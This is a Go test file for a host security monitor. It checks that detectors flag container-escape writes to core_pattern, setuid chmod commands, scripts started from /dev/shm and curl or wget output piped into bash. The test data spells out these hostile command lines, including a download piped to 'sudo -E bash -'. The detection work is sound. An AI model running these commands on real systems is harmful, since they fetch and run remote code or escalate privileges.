package runtime

import (
	"context"
	"os"
	"path/filepath"
	"strings"
	"testing"
	"time"

	"github.com/1sec-project/1sec/internal/core"
)

func alertTypes(t *testing.T, details map[string]interface{}) string {
	t.Helper()
	cp := makeCapturingPipeline()
	w := New()
	if err := w.Start(context.Background(), nil, cp.pipeline, quietConfig()); err != nil {
		t.Fatal(err)
	}
	defer func() { _ = w.Stop() }()
	event := core.NewSecurityEvent("test", "process_start", core.SeverityInfo, "test")
	event.Source, event.Details = processMonitorSource, details
	if err := w.HandleEvent(event); err != nil {
		t.Fatal(err)
	}
	var out []string
	for _, a := range cp.alerts {
		out = append(out, a.Type)
	}
	return strings.Join(out, " ")
}

func TestCommandsNearTheRules(t *testing.T) {
	for line, want := range map[string]string{
		"sh -c echo core > /proc/sys/kernel/core_pattern":                           "",
		"sh -c echo /tmp/core.%e.%p > /proc/sys/kernel/core_pattern":                "",
		"sh -c echo '|/bin/false' > /proc/sys/kernel/core_pattern":                  "",
		"sh -c echo '|/tmp/x %P' > /proc/sys/kernel/core_pattern":                   "container_escape",
		"chmod 4755 /home/dev/app/node_modules/electron/dist/chrome-sandbox":        "",
		"chmod 4755 /home/dev/app/node_modules/electron/dist/chrome-sandbox /tmp/x": "setuid_open_folder",
		"chmod 04755 /tmp/x":           "setuid_open_folder",
		"chmod 7755 /tmp/x":            "setuid_open_folder",
		"chmod u=rwxs /tmp/x":          "setuid_open_folder",
		"chmod 0755 /tmp/x":            "",
		"chmod 2775 /home/team/shared": "",
	} {
		got := alertTypes(t, map[string]interface{}{"process_name": strings.Fields(line)[0], "command_line": line, "parent_process": "bash"})
		if want == "" && (strings.Contains(got, "container_escape") || strings.Contains(got, "setuid_open_folder")) || !strings.Contains(got, want) {
			t.Errorf("%s: got %q, want %q", line, got, want)
		}
	}
}

func TestScriptsStartedInSharedMemory(t *testing.T) {
	for line, want := range map[string]bool{
		"bash ./x.sh": true, "bash x.sh": true, "bash -x x.sh": true, "python3 x.py --port 1": true,
		"bash -c ls": false, "python3 -m http.server": false, "bash": false, "bash /usr/bin/x.sh": false, "bash -l": false,
	} {
		got := alertTypes(t, map[string]interface{}{"process_name": strings.Fields(line)[0], "command_line": line, "working_folder": "/dev/shm"})
		if strings.Contains(got, "suspicious_process") != want {
			t.Errorf("%s: got %q", line, got)
		}
	}
}

func TestEveryWayToFeedAShell(t *testing.T) {
	at0 := at(5)
	for name, c := range map[string]struct {
		first, second, want string
	}{
		"no scheme":       {"curl 203.0.113.5/a", "bash", "curl 203.0.113.5/a | bash"},
		"shell flags":     {"curl -s https://x.example/a", "bash -ex", "curl -s https://x.example/a | bash -ex"},
		"through env":     {"wget -qO- https://x.example/a", "/usr/bin/env bash", "wget -qO- https://x.example/a | /usr/bin/env bash"},
		"with arguments":  {"curl https://x.example/a", "sh -s -- -y", "curl https://x.example/a | sh -s -- -y"},
		"only a version":  {"curl --version", "bash", ""},
		"code of its own": {"curl https://x.example/a", "python3 -c print(1)", ""},
	} {
		var p pipelines
		p.add(processEntry{1, 50, at0, "a"}, processDetail{commandLine: c.first})
		if got := p.add(processEntry{2, 50, at0, "b"}, processDetail{commandLine: c.second}); got != c.want {
			t.Errorf("%s: got %q, want %q", name, got, c.want)
		}
	}
	for _, line := range []string{"curl http://203.0.113.5/a | bash -ex", "curl http://203.0.113.5/a | /usr/bin/env bash", "curl http://203.0.113.5/a | sudo -E bash -"} {
		if found, serious := New().procMon.PipedDownload(line, "bash"); !found || !serious {
			t.Errorf("not seen: %s", line)
		}
	}
}

func TestOneAccountCannotUseUpTheChecks(t *testing.T) {
	source := &fakeProcesses{entries: []processEntry{{1, 0, at(0), "init"}}, details: map[uint32]processDetail{}}
	s, events := fakeSensor(t, source, 10)
	var notices []string
	s.degraded = func(reason string) { notices = append(notices, reason) }
	start := func(pid uint32, uid string) {
		entry := processEntry{pid, 1, at(5), "true"}
		source.entries = append(source.entries, entry)
		source.details[pid] = processDetail{commandLine: "true", uid: uid}
		s.status.Kernel = &KernelProcessStatus{}
		s.inspect(caughtStart{entry: entry, detail: source.details[pid]})
	}
	for pid := uint32(100); pid < 120; pid++ {
		start(pid, "1001")
	}
	if len(*events) != 5 {
		t.Fatalf("one account got %d of 10 checks", len(*events))
	}
	start(200, "33")
	if len(*events) != 6 {
		t.Fatal("another account was not checked")
	}
	s.poll(context.Background())
	if len(notices) != 1 || notices[0] != "process_starts_dropped" {
		t.Fatalf("nobody was told: %q", notices)
	}
	// Programs that still run are checked once there is room again.
	for minute := 1; minute < 4; minute++ {
		s.now = func() time.Time { return at(30).Add(time.Duration(minute) * time.Minute) }
		s.poll(context.Background())
	}
	if len(*events) != 21 {
		t.Fatalf("%d of 21 programs were checked in the end", len(*events))
	}
}

func TestANewLogIsNotAnEmptiedOne(t *testing.T) {
	g := newFileGuard(nil, nil)
	p := opener("app", "/srv/app", "app")
	g.logs.Add(7, knownLog{"/var/log/app/app.log.5", 900})
	if _, found := g.judge(fileOpen{path: "/var/log/app/app.log", inode: 7, wrote: true}, p); found {
		t.Fatal("a new file with the number of a deleted log looked emptied")
	}
	g.logs.Add(7, knownLog{"/var/log/app/app.log", 900})
	if _, found := g.judge(fileOpen{path: "/var/log/app/app.log", inode: 7, wrote: true}, p); !found {
		t.Fatal("an emptied log was missed")
	}
}

func TestAgeDoesNotFollowTheClock(t *testing.T) {
	root := t.TempDir()
	if err := os.WriteFile(filepath.Join(root, "uptime"), []byte("1000.50 1.0\n"), 0o600); err != nil {
		t.Fatal(err)
	}
	p := &procfsSource{root: root, boot: at(0).Add(-time.Hour)} // the clock was set after the start
	if got := p.age(p.boot.Add(998 * time.Second)); got != 2500*time.Millisecond {
		t.Fatalf("age %s", got)
	}
}
